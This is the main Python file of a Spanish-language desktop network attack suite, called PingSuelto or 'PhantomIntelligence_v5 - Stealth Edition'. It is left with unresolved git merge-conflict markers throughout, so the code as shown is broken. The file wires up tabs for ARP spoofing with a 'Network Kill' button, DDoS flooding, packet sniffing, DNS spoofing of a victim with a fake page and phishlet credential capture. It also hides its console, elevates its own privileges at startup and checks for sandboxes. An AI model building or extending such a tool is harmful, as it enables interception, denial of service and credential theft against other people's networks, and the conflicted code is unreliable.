"""
<<<<<<< HEAD
PingSuelto - Herramienta de red avanzada con CustomTkinter.
Arquitectura modular separada en funciones y módulos de soporte.
"""

# ── Evitar generación de __pycache__ y archivos compilados .pyc ───────────────
import sys
import os

_DIR_APP = os.path.dirname(os.path.abspath(__file__))
if _DIR_APP not in sys.path:
    sys.path.insert(0, _DIR_APP)

sys.dont_write_bytecode = True
os.environ["PYTHONDONTWRITEBYTECODE"] = "1"

# ── Ocultar consola y activar Alta Nitidez (High-DPI Awareness) en Windows ───
if sys.platform == "win32":
    import ctypes as _ctypes
    try:
        if "--debug" not in sys.argv and "--console" not in sys.argv:
            _ctypes.windll.user32.ShowWindow(_ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except Exception:
        pass
    # Activar modo Per-Monitor V2 DPI Awareness para fuentes y controles ultra-nítidos sin escalado borroso
    try:
        _ctypes.windll.user32.SetProcessDpiAwarenessContext(_ctypes.c_void_p(-4))
    except Exception:
        try:
            _ctypes.windll.shcore.SetProcessDpiAwareness(2)
        except Exception:
            try:
                _ctypes.windll.user32.SetProcessDPIAware()
            except Exception:
                pass
=======
PhantomIntelligence_v5 - Herramienta de red avanzada con CustomTkinter.
Arquitectura modular separada en funciones y módulos de soporte.
"""

# ── Ocultar ventana de consola en Windows antes de iniciar la UI ──────────────
import sys
import os

if sys.platform == "win32":
    import ctypes as _ctypes
    _ctypes.windll.user32.ShowWindow(_ctypes.windll.kernel32.GetConsoleWindow(), 0)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
# ─────────────────────────────────────────────────────────────────────────────

import customtkinter as ctk
import tkinter as tk
from tkinter import messagebox, filedialog
import threading
import time
import ctypes
import ipaddress

# Importar módulos de soporte
from modulos.config import *
from modulos.ui_helpers import *
from modulos.network_core import *
from modulos.system_utils import _auto_elevate, _restart_admin, _is_admin, is_sandbox
from modulos.logger_engine import LoggerEngine
from modulos.discovery import (
    clasificar_objetivo, _normalizar_mac, _buscar_ip_por_mac,
<<<<<<< HEAD
    _resolver_hostname, _es_hostname_valido,
=======
    _resolver_hostname,
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
)
from modulos.device_db import (
    guardar_escaneo, enriquecer_resultados, obtener_alias,
    establecer_alias, establecer_notas, obtener_notas,
<<<<<<< HEAD
    obtener_dispositivo, establecer_hostname,
=======
    obtener_dispositivo,
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
)

# Auto-elevación de privilegios al inicio
# (si no somos admin, lanza proceso elevado y termina INMEDIATAMENTE)
_auto_elevate()

# Inicializar variables globales con valores rápidos y actualizar config
MAC       = _mac_propia()     # Rápido (uuid)
GATEWAY   = "—"               # Se actualiza en background
IP_LOCAL  = "127.0.0.1"      # Se actualiza en background
DIR_BASE  = os.path.dirname(os.path.abspath(__file__))
<<<<<<< HEAD
LOGO_JPG  = os.path.join(DIR_BASE, "img", "logo.jpg")
LOGO_ICO  = os.path.join(DIR_BASE, "img", "logo.ico")

# Configurar ID de aplicación en Windows para que la barra de tareas muestre el icono del programa
if sys.platform == "win32":
    try:
        import ctypes
        ctypes.windll.shell32.SetCurrentProcessExplicitAppUserModelID("pingsuelto.app.suite")
    except Exception:
        pass


def _asegurar_logo_ico():
    """Genera el icono .ico para Windows a partir de logo.jpg si no existe."""
    try:
        if os.path.exists(LOGO_JPG) and not os.path.exists(LOGO_ICO):
            from PIL import Image
            im = Image.open(LOGO_JPG)
            im.save(LOGO_ICO, format="ICO", sizes=[(16, 16), (24, 24), (32, 32), (48, 48), (64, 64), (128, 128), (256, 256)])
    except Exception:
        pass


_asegurar_logo_ico()
=======
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

import modulos.config as config
config.MAC      = MAC
config.GATEWAY  = GATEWAY
config.IP_LOCAL = IP_LOCAL
config.DIR_BASE = DIR_BASE

# Importar módulos de funciones
from funciones.ghost   import GhostModule
from funciones.arp     import ARPModule
from funciones.mac     import MACModule
from funciones.scanner import ScannerModule
<<<<<<< HEAD
from funciones.stress  import StressModule
=======
from funciones.ddos    import DDOSModule
from funciones.sniffer import SnifferModule
from funciones.universal_proxy import UniversalProxyModule
from funciones.dns_spoof import DNSSpoofModule
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

# Dependencias opcionales
try:
    from scapy.all import conf
    SCAPY_OK = True
except Exception:
    SCAPY_OK = False

# Tema global
ctk.set_appearance_mode("Dark")
ctk.set_default_color_theme("blue")

<<<<<<< HEAD
# ─── Colores de estado de módulos (Alineados con el Sistema de Diseño) ───────
_MOD_ACTIVE_COLOR  = THEME["text_green"]   # verde esmeralda brillante (#34d399)
_MOD_IDLE_COLOR    = THEME["text_muted"]   # gris pizarra sutil (#64748b)
=======
# ─── Colores de estado de módulos ────────────────────────────────────────────
_MOD_ACTIVE_COLOR  = "#00e676"   # verde brillante  (módulo ON)
_MOD_IDLE_COLOR    = "#333333"   # gris oscuro       (módulo OFF)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe


def _init_network_bg():
    """Inicializa variables de red en background para no bloquear el arranque."""
    global GATEWAY, IP_LOCAL
    gw = _gateway()
    ip = _ip_local()
    GATEWAY   = gw
    IP_LOCAL  = ip
    config.GATEWAY  = gw
    config.IP_LOCAL = ip


import threading as _t_net
_t_net.Thread(target=_init_network_bg, daemon=True).start()


# ─────────────────────────────────────────────────────────────────────────────
class PinguExit:
<<<<<<< HEAD
    """Aplicación principal de PingSuelto."""

    def __init__(self, root: ctk.CTk):
        self.root = root
        self.root.title("PingSuelto")
        sw = self.root.winfo_screenwidth()
        sh = self.root.winfo_screenheight()
        win_w = min(1180, max(1020, sw - 40))
        win_h = min(820, max(700, sh - 60))
        self.root.geometry(f"{win_w}x{win_h}")
        self.root.minsize(1020, 700)
        self.root.configure(fg_color=THEME["bg_root"])

        # Configurar icono del programa en Windows (barra de título y barra de tareas)
        if os.path.exists(LOGO_ICO):
            try:
                self.root.iconbitmap(LOGO_ICO)
            except Exception:
                pass
        elif os.path.exists(LOGO_JPG):
            try:
                from PIL import ImageTk, Image
                self._app_icon_tk = ImageTk.PhotoImage(Image.open(LOGO_JPG))
                self.root.iconphoto(False, self._app_icon_tk)
            except Exception:
                pass
=======
    """Aplicación principal de PhantomIntelligence_v5."""

    def __init__(self, root: ctk.CTk):
        self.root = root
        self.root.title("PhantomIntelligence_v5 - Stealth Edition")
        self.root.geometry("1000x740")
        self.root.minsize(920, 620)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

        # Asegurarse de que las funciones del sistema estén disponibles
        import modulos.system_utils
        self._is_admin        = modulos.system_utils._is_admin
        self._auto_elevate    = modulos.system_utils._auto_elevate
        self._restart_admin_func = modulos.system_utils._restart_admin

        # Inicializar motor de logging
        self.logger_engine = LoggerEngine()

        # Inicializar módulos
<<<<<<< HEAD
        self.mac_module        = MACModule(self.logger_engine)
        self.ghost_module      = GhostModule(self.logger_engine, mac_module=self.mac_module)
        self.arp_module        = ARPModule(self.logger_engine)
        self.scanner_module    = ScannerModule(self.logger_engine)
        self.stress_module     = StressModule(self.logger_engine)
=======
        self.ghost_module      = GhostModule(self.logger_engine)
        self.arp_module        = ARPModule(self.logger_engine)
        self.mac_module        = MACModule(self.logger_engine)
        self.scanner_module    = ScannerModule(self.logger_engine)
        self.ddos_module       = DDOSModule(self.logger_engine)
        self.sniffer_module    = SnifferModule(self.logger_engine)
        self.proxy_module      = UniversalProxyModule(self.logger_engine)
        self.dns_spoof_module  = DNSSpoofModule(self.logger_engine)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

        # Variables de UI
        self._init_ui_vars()

        # Construir UI
        self._ui()

        # Iniciar bucle de vaciado de colas
        self._flush_loop()

        # Refrescar barra superior con datos de red cuando estén listos
        self._poll_network_info()

<<<<<<< HEAD
        # Manejador seguro de cierre para restauración limpia (Anti-Forense)
        self.root.protocol("WM_DELETE_WINDOW", self._on_window_close)

=======
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        if is_sandbox():
            self.logger_engine.log(
                "¡ADVERTENCIA: Entorno Sandbox / VM detectado! Algunas características nativas podrían fallar.",
                "warn"
            )
            self.logger_engine.write(
                self.consola,
                "\n[!] PRECAUCIÓN: Entorno Sandbox o Máquina Virtual detectado.\n"
                "[!] El comportamiento de la red estará filtrado por el hipervisor.\n\n"
            )

        # Validar Npcap/Scapy al inicio
        if not SCAPY_OK:
            self.root.after(400, self._check_npcap)

<<<<<<< HEAD
        # Mostrar pantalla de bienvenida (Splash Screen) con el logo al abrir
        self._mostrar_splash()

    # ── Splash Screen Inicial ────────────────────────────────────────────────
    def _mostrar_splash(self):
        """Muestra la pantalla de bienvenida con el logo de la suite al iniciar."""
        if not os.path.exists(LOGO_JPG):
            self.root.deiconify()
            return

        try:
            from PIL import Image
            self.root.withdraw()

            splash = ctk.CTkToplevel(self.root)
            splash.overrideredirect(True)
            splash.attributes("-topmost", True)

            splash_w, splash_h = 360, 470
            screen_w = self.root.winfo_screenwidth()
            screen_h = self.root.winfo_screenheight()
            x = (screen_w - splash_w) // 2
            y = (screen_h - splash_h) // 2
            splash.geometry(f"{splash_w}x{splash_h}+{x}+{y}")
            splash.configure(fg_color=THEME["bg_root"])

            card = ctk.CTkFrame(
                splash, fg_color=THEME["bg_card"], corner_radius=12,
                border_width=1, border_color=THEME["border"]
            )
            card.pack(fill="both", expand=True, padx=2, pady=2)

            im = Image.open(LOGO_JPG)
            self._splash_img = ctk.CTkImage(light_image=im, dark_image=im, size=(220, 294))

            lbl_logo = ctk.CTkLabel(card, image=self._splash_img, text="")
            lbl_logo.pack(pady=(22, 10))

            lbl_title = ctk.CTkLabel(
                card, text="⚡ PingSuelto",
                font=get_font("Segoe UI", 18, "bold"),
                text_color=THEME["text_cyan"]
            )
            lbl_title.pack()

            lbl_sub = ctk.CTkLabel(
                card, text="Iniciando suite de seguridad y red...",
                font=get_font("Segoe UI", 11),
                text_color=THEME["text_secondary"]
            )
            lbl_sub.pack(pady=(4, 12))

            pb = ctk.CTkProgressBar(card, width=240, height=4, progress_color=THEME["cyan"], fg_color=THEME["bg_card_inner"])
            pb.pack(pady=(0, 14))
            pb.start()

            cerrado = [False]

            def _cerrar_splash(*_):
                if cerrado[0]:
                    return
                cerrado[0] = True
                try:
                    pb.stop()
                    splash.destroy()
                except Exception:
                    pass

                try:
                    sw = self.root.winfo_screenwidth()
                    sh = self.root.winfo_screenheight()
                    win_w = min(1180, max(1020, sw - 40))
                    win_h = min(820, max(700, sh - 60))
                    mx = max(0, (sw - win_w) // 2)
                    my = max(0, (sh - win_h) // 2)
                    self.root.geometry(f"{win_w}x{win_h}+{mx}+{my}")
                except Exception:
                    pass

                self.root.deiconify()
                self.root.lift()
                self.root.focus_force()

            splash.bind("<Button-1>", _cerrar_splash)
            card.bind("<Button-1>", _cerrar_splash)
            lbl_logo.bind("<Button-1>", _cerrar_splash)

            # Ocultar splash y mostrar ventana principal tras 1.3 segundos
            self.root.after(1300, _cerrar_splash)

        except Exception:
            self.root.deiconify()

=======
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
    # ── UI Vars ──────────────────────────────────────────────────────────────
    def _init_ui_vars(self):
        """Inicializa variables de UI."""
        # Widgets principales
        self.nb             = None
        self.consola        = None
        self._lbl_net_info  = None   # label reactivo de la barra superior

        # Badges de estado por módulo: {nombre_key: CTkLabel}
        self._badges: dict[str, ctk.CTkLabel] = {}

        # ── ARP ──
<<<<<<< HEAD
        self.arp_obj       = None   # Objetivo: IP, MAC o hostname
=======
        self.arp_obj      = None   # Objetivo: IP, MAC o hostname
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        self.arp_gw        = None
        self.arp_int       = None
        self.arp_stealth   = None
        self.arp_jitter    = None
        self.arp_oui_var   = None
        self.arp_track     = None   # Seguimiento dinámico (IP cambiante)
<<<<<<< HEAD
        self.arp_garp      = None   # Gratuitous ARP broadcast / dirigido
        self.arp_ipv6      = None   # Supresión IPv6 (Router Advertisement Lifetime=0)
        self.arp_pinning   = None   # Blindaje ARP Local (ARP Pinning)
        self.arp_multi     = None   # Modo multi-target
        self.arp_start_btn = None
        self.arp_netkill_btn = None  # Botón Network Kill (toda la red)
        self.arp_stop_btn  = None
        self.arp_out       = None
        self.arp_diag_out  = None   # Segunda terminal: diagnóstico / resolver
        self._arp_cfg_win  = None   # Referencia a la ventana de configuración ARP
        self._arp_pulse_job = None  # after() ID para animación pulse del botón start

        # ── MAC ──
        self.mac_iface        = None
        self.mac_nueva        = None
        self.mac_oui          = None
        self.mac_out          = None
        self.mac_status_badge = None
        self.mac_lbl_actual   = None
        self.mac_lbl_original = None
        self.mac_lbl_admin    = None
        self._mac_ifaces_cache = []
=======
        self.arp_garp      = None   # Gratuitous ARP broadcast
        self.arp_multi     = None   # Modo multi-target
        self.arp_start_btn = None
        self.arp_stop_btn  = None
        self.arp_out       = None

        # ── MAC ──
        self.mac_iface = None
        self.mac_nueva = None
        self.mac_oui   = None
        self.mac_out   = None
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

        # ── Scanner ──
        self.scan_rango   = None
        self.scan_timeout = None
        self.scan_btn     = None
        self.scan_results_frame = None   # frame con filas interactivas
        self.scan_filter_var = None      # filtro en tiempo real
        self._scan_results_data = []     # datos crudos del último escaneo
        self._scan_hdr_frame = None      # header de la tabla

<<<<<<< HEAD
        # ── Satura (Pruebas de Estrés) ──
        self.stress_ip                 = None
        self.stress_pto                = None
        self.stress_threads            = None
        self.stress_duration_var       = None
        self.stress_modo               = None
        self.stress_modo_menu          = None
        self.stress_ua_rot             = None
        self.stress_ua_switch          = None
        self.stress_start_btn          = None
        self.stress_stop_btn           = None
        self.stress_out                = None
        self.stress_status_badge       = None
        self.stress_lbl_latency_tile   = None
        self.stress_lbl_pps_tile       = None
        self.stress_lbl_mbps_tile      = None
        self.stress_lbl_total_tile     = None
        self.stress_lbl_mode_info      = None
        self.stress_target_profile_var = None
        self.stress_lbl_profile_status = None
        self.stress_port_presets_frame = None
        self.stress_prof_btns          = {}
        self._stress_poll_job          = None

        # ── Ghost ──
        self.ghost_hostname     = None
        self.ghost_out          = None
        self.ghost_status_badge = None
        self.ghost_lbl_hostname = None
        self.ghost_lbl_ttl      = None
        self.ghost_lbl_env      = None
        self.ghost_lbl_admin    = None
        self.ghost_lbl_icmp     = None
        self.ghost_lbl_llmnr    = None
        self.ghost_lbl_backup   = None
        self.ghost_preset_menu  = None
        self.ghost_ttl_opt      = None
        self.ghost_profile_menu = None
        self.ghost_iface_menu   = None
        self.ghost_btn_icmp     = None
        self.ghost_btn_llmnr    = None
=======
        # ── DDoS ──
        self.ddos_ip        = None
        self.ddos_pto       = None
        self.ddos_modo      = None
        self.ddos_start_btn = None
        self.ddos_stop_btn  = None
        self.ddos_out       = None

        # ── Sniffer ──
        self.sniff_filtro    = None
        self.sniff_start_btn = None
        self.sniff_stop_btn  = None
        self.sniff_count     = None
        self.sniff_out       = None

        # ── DNS Spoofing ──
        self.dns_dom        = None   # Entry: dominio
        self.dns_victima    = None   # Entry: IP víctima
        self.dns_pagina_var = None   # StringVar: página falsa
        self.dns_start_btn  = None
        self.dns_stop_btn   = None
        self.dns_out        = None

        # ── CAPTURA ──
        self.cap_out          = None
        self.cap_server_btn   = None
        self.cap_stop_btn     = None
        self.cap_proxy_btn    = None
        self.cap_phishlet_var = None
        self.cap_target       = None

        # ── Ghost ──
        self.ghost_hostname = None
        self.ghost_out      = None
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

    # ── Write / Log helpers ───────────────────────────────────────────────────
    def _write(self, widget, text):
        """Escribe en un widget usando el motor de logging."""
        self.logger_engine.write(widget, text)

    def _log(self, msg: str, tipo: str = "info"):
        """Añade mensaje al log global."""
        self.logger_engine.log(msg, tipo)

    # ── Badge helpers ─────────────────────────────────────────────────────────
    def _badge_set(self, key: str, active: bool):
        """Activa o desactiva un badge de estado de módulo."""
        lbl = self._badges.get(key)
        if lbl:
            lbl.configure(
                text_color=_MOD_ACTIVE_COLOR if active else _MOD_IDLE_COLOR
            )

    def _make_status_bar(self):
        """Crea la barra de estado inferior con badges de módulos activos."""
<<<<<<< HEAD
        bar = ctk.CTkFrame(
            self.root, height=24, corner_radius=0,
            fg_color=THEME["bg_header"],
            border_width=1, border_color=THEME["border_subtle"]
        )
=======
        bar = ctk.CTkFrame(self.root, height=22, corner_radius=0, fg_color="#080808")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        bar.pack(fill="x", side="bottom")
        bar.pack_propagate(False)

        modules = [
            ("arp",    "⚡ ARP"),
<<<<<<< HEAD
            ("stress", "⚡ Satura"),
        ]
        ctk.CTkLabel(
            bar, text="Estado módulos: ",
            font=get_font("Segoe UI", 9, "bold"),
            text_color=THEME["text_muted"]
        ).pack(side="left", padx=(10, 2))
        for key, label in modules:
            lbl = ctk.CTkLabel(
                bar, text=f"  {label}  ",
                font=get_font("Segoe UI", 9, "bold"),
                text_color=_MOD_IDLE_COLOR,
                fg_color=THEME["bg_badge"],
                corner_radius=4
=======
            ("ddos",   "💥 DDoS"),
            ("sniff",  "📡 Sniffer"),
            ("dns",    "🌐 DNS"),
        ]
        ctk.CTkLabel(bar, text="Estado: ", font=ctk.CTkFont(size=9),
                     text_color="#444444").pack(side="left", padx=(8, 2))
        for key, label in modules:
            lbl = ctk.CTkLabel(
                bar, text=label,
                font=ctk.CTkFont(size=9, weight="bold"),
                text_color=_MOD_IDLE_COLOR
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            )
            lbl.pack(side="left", padx=4)
            self._badges[key] = lbl

    # ── Network info reactive polling ─────────────────────────────────────────
    def _poll_network_info(self):
        """Comprueba si la red ya cargó y actualiza el label. Se repite hasta que haya datos."""
        gw = config.GATEWAY
        ip = config.IP_LOCAL
<<<<<<< HEAD
        mac = config.MAC or MAC
        if self._lbl_net_info:
            ready = (gw != "—" and ip != "127.0.0.1")
            self._lbl_net_info.configure(
                text=f"🌐 GW: {gw}   │   💻 IP: {ip}   │   🔌 MAC: {mac}",
                text_color=THEME["text_cyan"] if ready else THEME["text_muted"]
=======
        if self._lbl_net_info:
            self._lbl_net_info.configure(
                text=f"GW: {gw}   IP: {ip}   MAC: {MAC}",
                text_color="#90a4ae" if (gw != "—" and ip != "127.0.0.1") else "#555555"
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            )

        # Rellenar el campo Gateway de ARP automáticamente cuando esté disponible
        if gw and gw != "—" and self.arp_gw is not None:
            valor_actual = self.arp_gw.get().strip()
            if valor_actual in ("", "—"):
                self.arp_gw.delete(0, "end")
                self.arp_gw.insert(0, gw)

        # Rellenar el rango de red del Escáner automáticamente cuando esté disponible
        if gw and gw != "—" and self.scan_rango is not None:
            rango_actual = self.scan_rango.get().strip()
            rango_real   = self.scanner_module.get_default_range()
            # Solo actualiza si el campo tiene el valor por defecto genérico o está vacío
            if rango_actual in ("", "192.168.1.0/24"):
                self.scan_rango.delete(0, "end")
                self.scan_rango.insert(0, rango_real)

        # Si aún no tenemos datos reales, seguimos preguntando cada 500ms
        if gw == "—" or ip == "127.0.0.1":
            self.root.after(500, self._poll_network_info)


<<<<<<< HEAD
    def _switch_tab(self, tab_name: str):
        """Cambia a la pestaña indicada en el TabView principal."""
        if self.nb:
            try:
                self.nb.set(tab_name)
            except Exception:
                pass

    # ── UI principal ──────────────────────────────────────────────────────────
    def _ui(self):
        """Construye la interfaz de usuario con diseño moderno y nítido."""
        # Barra superior estilizada con altura generosa y elementos nítidos
        top = ctk.CTkFrame(
            self.root, height=54, corner_radius=0,
            fg_color=THEME["bg_header"],
            border_width=1, border_color=THEME["border"]
        )
        top.pack(fill="x")
        top.pack_propagate(False)

        # Logo del programa en la barra superior
        self._header_logo_img = None
        if os.path.exists(LOGO_JPG):
            try:
                from PIL import Image
                _pil_hdr = Image.open(LOGO_JPG)
                # Proporción original (479x640): 28x37
                self._header_logo_img = ctk.CTkImage(light_image=_pil_hdr, dark_image=_pil_hdr, size=(28, 37))
                ctk.CTkLabel(top, image=self._header_logo_img, text="").pack(side="left", padx=(14, 6))
            except Exception:
                pass

        ctk.CTkLabel(
            top, text="⚡ PingSuelto",
            font=get_font("Segoe UI", 16, "bold"),
            text_color=THEME["text_cyan"]
        ).pack(side="left", padx=(4 if self._header_logo_img else 14, 14))

        right_frame = ctk.CTkFrame(top, fg_color="transparent")
        right_frame.pack(side="right", fill="y", padx=12)

        if not self._is_admin():
            self._btn(right_frame, "🛡️ Reiniciar como Admin", self._restart_admin,
                      THEME["red"], width=175, height=32, corner_radius=6).pack(side="left", padx=(0, 12), pady=11)
        else:
            adm_frame = ctk.CTkFrame(
                right_frame, fg_color="#064e3b", corner_radius=6,
                border_width=1, border_color="#059669"
            )
            adm_frame.pack(side="left", padx=(0, 10), pady=10)
            adm_lbl = ctk.CTkLabel(
                adm_frame, text="  🛡️ Admin (Privilegiado)  ",
                font=get_font("Segoe UI", 11, "bold"),
                text_color="#6ee7b7"
            )
            adm_lbl.pack(padx=6, pady=4)

        # Frame pill para info de red con tipografía nítida y destacada
        net_pill = ctk.CTkFrame(
            right_frame, fg_color="#101522", corner_radius=6,
            border_width=1, border_color="#1e293b"
        )
        net_pill.pack(side="left", pady=10, padx=(0, 4))

        self._lbl_net_info = ctk.CTkLabel(
            net_pill,
            text=f"🌐 GW: {GATEWAY}   │   💻 IP: {IP_LOCAL}   │   🔌 MAC: {MAC}",
            font=get_font("Consolas", 11, "bold"),
            text_color="#38bdf8"
        )
        self._lbl_net_info.pack(padx=12, pady=4)
=======
    # ── UI principal ──────────────────────────────────────────────────────────
    def _ui(self):
        """Construye la interfaz de usuario."""
        # Barra superior
        top = ctk.CTkFrame(self.root, height=46, corner_radius=0, fg_color="#080808")
        top.pack(fill="x")
        top.pack_propagate(False)

        ctk.CTkLabel(
            top, text=" ⚡ PhantomIntelligence_v5 - Stealth Edition",
            font=ctk.CTkFont(size=18, weight="bold"),
            text_color="#4fc3f7"
        ).pack(side="left", padx=12)

        right_frame = ctk.CTkFrame(top, fg_color="transparent")
        right_frame.pack(side="right", fill="y")

        if not self._is_admin():
            self._btn(right_frame, "🛡️ Reiniciar como Admin", self._restart_admin,
                      "#b71c1c", width=140, height=28).pack(side="left", padx=(0, 15), pady=9)

        # Label reactivo (texto y color se actualizan en _poll_network_info)
        self._lbl_net_info = ctk.CTkLabel(
            right_frame,
            text=f"GW: {GATEWAY}   IP: {IP_LOCAL}   MAC: {MAC}",
            font=ctk.CTkFont(size=10),
            text_color="#555555"
        )
        self._lbl_net_info.pack(side="left", padx=14)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

        # ── Elementos fijos inferiores (anclados abajo con side="bottom" para que siempre sean visibles) ──
        # 1. Barra de estado inferior con badges
        self._make_status_bar()

<<<<<<< HEAD
        # 2. Consola de registro global (compacta para dar mayor protagonismo al área principal)
        self.consola = _out(self.root, height=5, expand=False, side="bottom", padx=12, pady=(0, 4))

        # 3. Barra de control del registro global (justo encima de la consola)
        bar = ctk.CTkFrame(
            self.root, height=26, corner_radius=0,
            fg_color=THEME["bg_header"],
            border_width=1, border_color=THEME["border_subtle"]
        )
        bar.pack(fill="x", side="bottom")
        bar.pack_propagate(False)

        ctk.CTkLabel(
            bar, text="  📋 REGISTRO GLOBAL",
            font=get_font("Segoe UI", 10, "bold"),
            text_color=THEME["text_secondary"]
        ).pack(side="left", padx=8)

        # Botones de la barra de registro
        _bf_log = ctk.CTkFrame(bar, fg_color="transparent")
        _bf_log.pack(side="right", padx=6)

        _btn(_bf_log, "💾 Guardar", self._log_guardar, THEME["slate_btn"],
             width=78, height=20, corner_radius=4, font=get_font("Segoe UI", 9, "bold")).pack(side="left", padx=2, pady=3)

        _btn(_bf_log, "📋 Copiar", self._log_copiar, THEME["slate_btn"],
             width=74, height=20, corner_radius=4, font=get_font("Segoe UI", 9, "bold")).pack(side="left", padx=2, pady=3)

        _btn(_bf_log, "🗑️ Limpiar", lambda: self.consola.delete("1.0", "end"), THEME["slate_btn"],
             width=74, height=20, corner_radius=4, font=get_font("Segoe UI", 9, "bold")).pack(side="left", padx=(2, 6), pady=3)

        # ── Pestañas principales ──
=======
        # 2. Consola de registro global (siempre visible, altura ampliada para ver bien los registros)
        self.consola = _out(self.root, height=6, expand=False, side="bottom", padx=12, pady=(0, 4))

        # 3. Barra de control del registro global (justo encima de la consola)
        bar = ctk.CTkFrame(self.root, height=24, corner_radius=0, fg_color="#0d0d0d")
        bar.pack(fill="x", side="bottom")
        bar.pack_propagate(False)

        ctk.CTkLabel(bar, text=" REGISTRO GLOBAL",
                     font=ctk.CTkFont(size=10, weight="bold"),
                     text_color="#546e7a").pack(side="left", padx=8)

        # Botones de la barra de registro
        _bf_log = ctk.CTkFrame(bar, fg_color="transparent")
        _bf_log.pack(side="right", padx=4)

        ctk.CTkButton(_bf_log, text="💾 Guardar",   width=68, height=18,
                      font=ctk.CTkFont(size=10),
                      fg_color="#1a1a1a", hover_color="#252525",
                      command=self._log_guardar
                      ).pack(side="left", padx=2, pady=3)

        ctk.CTkButton(_bf_log, text="📋 Copiar",    width=68, height=18,
                      font=ctk.CTkFont(size=10),
                      fg_color="#1a1a1a", hover_color="#252525",
                      command=self._log_copiar
                      ).pack(side="left", padx=2, pady=3)

        ctk.CTkButton(_bf_log, text="Limpiar",      width=60, height=18,
                      font=ctk.CTkFont(size=10),
                      fg_color="#1a1a1a", hover_color="#252525",
                      command=lambda: self.consola.delete("1.0", "end")
                      ).pack(side="left", padx=(2, 8), pady=3)

        # ── Pestañas principales (se expanden llenando TODO el espacio central) ──
        self.nb = ctk.CTkTabview(
            self.root, corner_radius=8,
            fg_color="#141414",
            segmented_button_fg_color="#0d0d0d",
            segmented_button_selected_color="#0d47a1",
            segmented_button_unselected_color="#0d0d0d",
            segmented_button_selected_hover_color="#1565c0",
            text_color="#9e9e9e",
            text_color_disabled="#444444",
        )
        self.nb.pack(fill="both", expand=True, padx=12, pady=(6, 2))

>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        tabs = [
            ("🔍 Escáner",     self._build_scanner),
            ("⚡ ARP",         self._build_arp),
            ("🎭 MAC",         self._build_mac),
            ("👻 GHOST",       self._build_ghost),
<<<<<<< HEAD
            ("⚡ Satura",       self._build_stress),
        ]

        self.nb = ctk.CTkTabview(
            self.root, corner_radius=8,
            fg_color=THEME["bg_tab_view"],
            segmented_button_selected_color=THEME["blue"],
            segmented_button_selected_hover_color=THEME["blue_hover"],
            segmented_button_font=get_font("Segoe UI", 12, "bold"),
        )
        self.nb.pack(fill="both", expand=True, padx=12, pady=(6, 2))

=======
            ("💥 DDoS",        self._build_ddos),
            ("📡 Sniffer",     self._build_sniffer),
            ("🌐 DNS",         self._build_dns),
            ("🪤 CAPTURA",     self._build_captura),
        ]
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        for nombre, fn in tabs:
            self.nb.add(nombre)
            fn(self.nb.tab(nombre))

        # Tags de color para la consola
        for tag, color in COL.items():
            self.consola.tag_config(tag, foreground=color)

<<<<<<< HEAD
        self._log("[*] PingSuelto listo.", "ok")
=======
        self._log("[*] PhantomIntelligence_v5 listo.", "ok")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        if not self._is_admin():
            self._log("[!] ATENCIÓN: Funciones ocultas desactivadas sin modo Administrador.", "warn")
        if not SCAPY_OK:
            self._log("[!] Scapy no disponible — instala Npcap: https://npcap.com/#download", "err")

    # ── Log toolbar actions ───────────────────────────────────────────────────
    def _log_copiar(self):
        """Copia el contenido del log global al portapapeles."""
        try:
            texto = self.consola.get("1.0", "end")
            self.root.clipboard_clear()
            self.root.clipboard_append(texto)
        except Exception as e:
            messagebox.showinfo("Copiar Log", f"Error: {e}", parent=self.root)

    def _log_guardar(self):
        """Guarda el log global en un archivo de texto."""
        try:
            ruta = filedialog.asksaveasfilename(
                title="Guardar log",
                defaultextension=".txt",
                filetypes=[("Texto", "*.txt"), ("Todos", "*.*")],
                initialfile=f"phantom_log_{time.strftime('%Y%m%d_%H%M%S')}.txt",
            )
            if ruta:
                with open(ruta, "w", encoding="utf-8") as f:
                    f.write(self.consola.get("1.0", "end"))
        except Exception as e:
            messagebox.showerror("Error", f"No se pudo guardar: {e}", parent=self.root)

    # ── Helpers de UI ─────────────────────────────────────────────────────────
<<<<<<< HEAD
    def _btn(self, parent, text, cmd, color=None, **kw):
=======
    def _btn(self, parent, text, cmd, color="#1565c0", **kw):
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        """Botón estándar."""
        return _btn(parent, text, cmd, color, **kw)

    def _flush_loop(self):
        """Bucle de vaciado de colas."""
<<<<<<< HEAD
        self.logger_engine.flush_queues(self.root, self.consola)
=======
        self.logger_engine.flush_queues(self.root, self.consola, self.sniff_count)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        self.root.after(80, self._flush_loop)

    def _restart_admin(self):
        """Reinicia como administrador."""
        try:
            self._restart_admin_func()
            self.root.destroy()
        except Exception as e:
            messagebox.showerror("Error", f"No se pudo elevar privilegios: {e}", parent=self.root)

    def _npcap_warn(self):
        """Muestra advertencia de Npcap/Scapy."""
        messagebox.showerror(
            "Npcap/Scapy requerido",
            "Scapy o Npcap no están instalados.\n\n"
            "1) Ejecuta en consola: pip install scapy\n"
            "2) Descarga Npcap: https://npcap.com/#download\n"
            "   (Activa 'WinPcap API-compatible mode' al instalar).",
            parent=self.root
        )

    # ═════════════════════════════════════════════════════════════════════════
    #  CONSTRUCCIÓN DE PESTAÑAS
